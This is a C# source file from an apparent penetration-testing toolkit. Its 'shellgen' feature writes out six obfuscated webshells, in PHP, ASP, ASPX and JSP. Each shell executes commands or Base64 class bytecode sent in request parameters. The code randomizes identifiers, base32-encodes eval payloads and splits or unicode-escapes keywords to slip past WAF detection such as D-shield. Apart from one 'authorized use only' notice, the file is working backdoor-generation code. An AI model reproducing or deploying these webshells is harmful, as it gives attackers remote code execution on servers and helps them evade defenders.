using System.Text;
using System.Text.RegularExpressions;

namespace PlutoxShell.Builtin.Native.Features.Generators;

/// <summary>六种 Webshell 模板的纯 C# 生成器。</summary>
public sealed class ShellGenFeature : INativeFeature
{
    private static readonly Dictionary<string, (string Name, string Extension, string Usage)> Languages = new(StringComparer.OrdinalIgnoreCase)
    {
        ["php"] = ("PHP 密码模式", "php", "GET ?pass=pureqh，POST 参数 zero"),
        ["php_d"] = ("PHP D 盾变体", "php", "任意 GET 请求触发，POST 参数 zero"),
        ["asp"] = ("ASP VBScript", "asp", "GET 随机参数名传递命令"),
        ["aspx"] = ("ASPX Jscript 密码模式", "aspx", "POST 参数 pureqh"),
        ["aspx_d"] = ("ASPX Jscript D 盾变体", "aspx", "POST 参数 zero"),
        ["jsp"] = ("JSP ClassLoader", "jsp", "GET 参数 zero 传递 Base64 CLASS 字节码"),
    };

    public string Id => "shellgen";

    public async Task<NativeScanResult> ExecuteAsync(NativeScanRequest request, NativeExecutionContext context, CancellationToken cancellationToken)
    {
        var language = request.Option("language").Trim().ToLowerInvariant();
        if (!Languages.TryGetValue(language, out var info))
            throw new InvalidOperationException("请选择有效的 Shell 语言：php、php_d、asp、aspx、aspx_d、jsp");

        context.Progress(20, $"正在生成 {info.Name}");
        var content = Generate(language, Random.Shared);
        cancellationToken.ThrowIfCancellationRequested();
        var path = request.Output;
        if (string.IsNullOrWhiteSpace(path))
            path = Path.Combine(context.OutputDirectory, $"shell_{language}_{DateTime.Now:yyyyMMdd_HHmmss}.{info.Extension}");
        else if (!path.EndsWith($".{info.Extension}", StringComparison.OrdinalIgnoreCase))
            path += $".{info.Extension}";
        path = Path.GetFullPath(path);
        Directory.CreateDirectory(Path.GetDirectoryName(path) ?? context.OutputDirectory);
        await File.WriteAllTextAsync(path, content, new UTF8Encoding(false), cancellationToken).ConfigureAwait(false);

        var extra = "";
        if (language == "asp")
        {
            var match = Regex.Match(content, "request\\(\"([A-Z]{4})\"\\)");
            if (match.Success) extra = $"，本次参数名 {match.Groups[1].Value}";
        }
        context.Progress(90, "写入生成文件");
        context.Log($"文件已保存：{path}", "success");
        var result = new NativeScanResult { Summary = $"{info.Name} 已生成" };
        result.Files.Add(path);
        result.Records.Add(new NativeScanRecord
        {
            Title = "访问方式",
            Value = info.Usage + extra,
            Status = "success",
            Detail = "仅限已获得合法授权的系统使用",
            Data = { ["language"] = language, ["file"] = path },
        });
        result.Records.Add(new NativeScanRecord { Title = "生成内容", Value = content, Status = "code" });
        return result;
    }

    public static string Generate(string language, Random random) => language.ToLowerInvariant() switch
    {
        "php" => Php(random, false),
        "php_d" => Php(random, true),
        "asp" => Asp(random),
        "aspx" => Aspx(random, false),
        "aspx_d" => Aspx(random, true),
        "jsp" => Jsp(random),
        _ => throw new InvalidOperationException($"不支持的 Shell 语言：{language}"),
    };

    private static string Name(Random random, int length)
    {
        const string chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
        var pool = chars.ToCharArray();
        for (var i = pool.Length - 1; i > 0; i--)
            (pool[i], pool[random.Next(i + 1)]) = (pool[random.Next(i + 1)], pool[i]);
        return new string(pool, 0, length);
    }

    private static string Keys(Random random, int length)
    {
        const string chars = "`~-=!@#$%^&_+?<>|:[]abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        var pool = chars.ToCharArray();
        for (var i = pool.Length - 1; i > 0; i--)
            (pool[i], pool[random.Next(i + 1)]) = (pool[random.Next(i + 1)], pool[i]);
        return new string(pool, 0, length);
    }

    private static string Php(Random random, bool direct)
    {
        var passwordCheck = direct ? "" : "            if(md5($_GET[\"pass\"])==\"df24bfd1325f82ba5fd3d3be2450096e\"){\n";
        var passwordClose = direct ? "" : "            }\n";
        var template = """
<?php
class @C@{
        public $@P1@ = null;
        public $@P2@ = null;
        function __construct(){
@PASSWORD@        $this->@P1@ = 'mv3gc3bierpvat2tkrnxuzlsn5ossoy';
        $this->@P2@ = @@F2@($this->@P1@);
        @eval(@D@.$this->@P2@.@D@);
@CLOSE@        }}
new @C@();
function @F1@($@V1@){
    $BASE32_ALPHABET = 'abcdefghijklmnopqrstuvwxyz234567';
    $@R@ = '';
    $v = 0;
    $vbits = 0;
    for ($i = 0, $j = strlen($@V1@); $i < $j; $i++){
        $v <<= 8;
        $v += ord($@V1@[$i]);
        $vbits += 8;
        while ($vbits >= 5) {
            $vbits -= 5;
            $@R@ .= $BASE32_ALPHABET[$v >> $vbits];
            $v &= ((1 << $vbits) - 1);
        }
    }
    if ($vbits > 0){
        $v <<= (5 - $vbits);
        $@R@ .= $BASE32_ALPHABET[$v];
    }
    return $@R@;
}
function @F2@($@V1@){
    $@R@ = '';
    $v = 0;
    $vbits = 0;
    for ($i = 0, $j = strlen($@V1@); $i < $j; $i++){
        $v <<= 5;
        if ($@V1@[$i] >= 'a' && $@V1@[$i] <= 'z'){
            $v += (ord($@V1@[$i]) - 97);
        } elseif ($@V1@[$i] >= '2' && $@V1@[$i] <= '7') {
            $v += (24 + $@V1@[$i]);
        } else {
            exit(1);
        }
        $vbits += 5;
        while ($vbits >= 8){
            $vbits -= 8;
            $@R@ .= chr($v >> $vbits);
            $v &= ((1 << $vbits) - 1);
        }
    }
    return $@R@;
}
?>
""";
        return template.Replace("@C@", Name(random, 4)).Replace("@P1@", Name(random, 4))
            .Replace("@P2@", Name(random, 4)).Replace("@PASSWORD@", passwordCheck).Replace("@CLOSE@", passwordClose)
            .Replace("@D@", "\"/*" + Keys(random, 7) + "*/\"")
            .Replace("@F1@", Name(random, 4)).Replace("@F2@", Name(random, 4))
            .Replace("@V1@", Name(random, 4)).Replace("@R@", Name(random, 4));
    }

    private static string Asp(Random random)
    {
        var reader = Name(random, 4);
        var parameter = Name(random, 4);
        var runner = Name(random, 4);
        return $"""
<%
<!--
Function {reader}():
    {reader} = request("{parameter}")
End Function

Function {runner}():
    execUte({reader}())
End Function
{runner}()
-->
%>
""";
    }

    private static string Aspx(Random random, bool direct)
    {
        var p = Name(random, 4);
        var p1 = Name(random, 4);
        var f = Name(random, 4);
        var f1 = Name(random, 4);
        var p2 = Name(random, 4);
        var p3 = Name(random, 4);
        var key = direct ? "zero" : "pureqh";
        var body = direct
            ? $"function {f}()\n{{\nvar {p}=Request.Form[\"{key}\"];\nreturn {p};\n}}\nfunction {f1}()\n{{\nvar {p1}=\"unsa\",{p3}=\"fe\",{p2}={p1}+{p3};\neval({f}(),{p2});\n}}\n{f1}()"
            : $"var {p}=Request.Form[\"{key}\"];\nvar {p1}=\"unsa\",{p3}=\"fe\",{p2}={p1}+{p3};\nfunction {f}()\n{{\nreturn {p};\n}}\nfunction {f1}()\n{{\n    eval({f}(),{p2});\n}}\n{f1}()";
        return "<%@ Page Language=\"Jscript\" Debug=true%>\n<%\n" + body + "\n%>";
    }

    private static string Jsp(Random random)
    {
        var c = Name(random, 4);
        var loader = Name(random, 4);
        string Pick(string escaped, char plain) => random.Next(2) == 0 ? escaped : plain.ToString();
        var decoder = Pick("\\u0042", 'B') + Pick("\\u0041", 'A') + Pick("\\u0053", 'S') + Pick("\\u0045", 'E') +
                      Pick("\\u0036", '6') + Pick("\\u0034", '4') + Pick("\\u0044", 'D') + Pick("\\u0065", 'e') +
                      Pick("\\u0063", 'c') + Pick("\\u006f", 'o') + Pick("\\u0064", 'd') + Pick("\\u0065", 'e') + Pick("\\u0072", 'r');
        return "<%!class " + c + " extends ClassLoader{ " + c + "(ClassLoader " + loader + "){ super(" + loader + "); }" +
               "public Class g(byte []b){ return super.defineClass(b,0,b.length); }}%>" +
               "<% String cls=request.getParameter(\"zero\");if(cls!=null){ new " + c +
               "(this.\\u0067etClass().\\u0067etClassLoader()).g(new sun.misc." + decoder +
               "().decodeBuffer(cls)).newInstance().equals(pageContext); }%>\n";
    }
}
